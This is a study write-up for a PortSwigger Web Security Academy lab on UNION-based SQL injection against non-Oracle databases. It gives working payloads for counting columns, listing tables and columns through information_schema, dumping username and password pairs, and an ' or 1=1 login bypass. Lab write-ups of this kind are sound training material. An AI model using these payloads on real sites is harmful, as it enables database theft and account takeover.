---
description: >-
  Enumeration of Non-oracle Databases notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Enumeration of Non-oracle Databases

### SQL Injection Attack, Listing the Database Contents on Non-Oracle Databases

{% embed url="https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle" %}

#### Contexte

* Vulnerable parameter: `category` filter (injection via `WHERE`).
* The application returns SQL results in the answer, allowing `UNION`-based extraction.

#### Objective

* Identify the name of the table containing the identifiers, discover its columns, extract `username` / `password` pairs and connect as `administrator`.

#### Metodología (concise Phases)

1. **Determine the number of columns**\
Example:

    ```sql
    ' ORDER BY 2-- -
    ' ORDER BY 3-- -
    ```

* Increase the index until you cause an error → know the number of columns for `UNION`.
2. **Valider `UNION SELECT`**\
Example (2 columns):

    ```sql
    ' UNION SELECT '1','2'-- -
    ```

* Adapt to returned N columns (use `NULL` for irrelevant columns).
3. ** List tables** (non-Oracle basis — `information_schema`)

    ```sql
    ' UNION SELECT NULL, table_name
      FROM information_schema.tables
      WHERE table_schema = 'public'-- -
    ```

* Allows you to list tables in the `public` scheme (Postgres/MySQL compatible).
4. List columns of an identified table

```sql
' UNION SELECT NULL, column_name
  FROM information_schema.columns
  WHERE table_schema = 'public' AND table_name = 'users_arejzy'-- -
```

* Replace `users_arejzy` with the discovery table.

5. Extract Content (dump)

Example (columns identified password\ qxbwwb, username\ lidnwi):

```sql
' UNION SELECT password_qxbwwb, username_lidnwi
  FROM users_arejzy-- -
```

* Adjust the order/type of columns according to the vulnerable request (use `CAST`/`CONCAT`/`NULL` if necessary).

6. Bypass / login

* Once username = administrator and password recovered, connect via authentication page.
* Alternatively, use a payload of auth bypass if the table is not directly accessible (e.g. username = ' or 1=1-- -), but direct exfiltration is preferable for proof.

#### Expected Result

* List of table names, columns, then dump credentials.
* Successful connection as `administrator` using exfilted identifiers.

#### Impact

* Compromise accounts (complete escalation if admin), extract sensitive information, change/deletion of data, possible extortion.
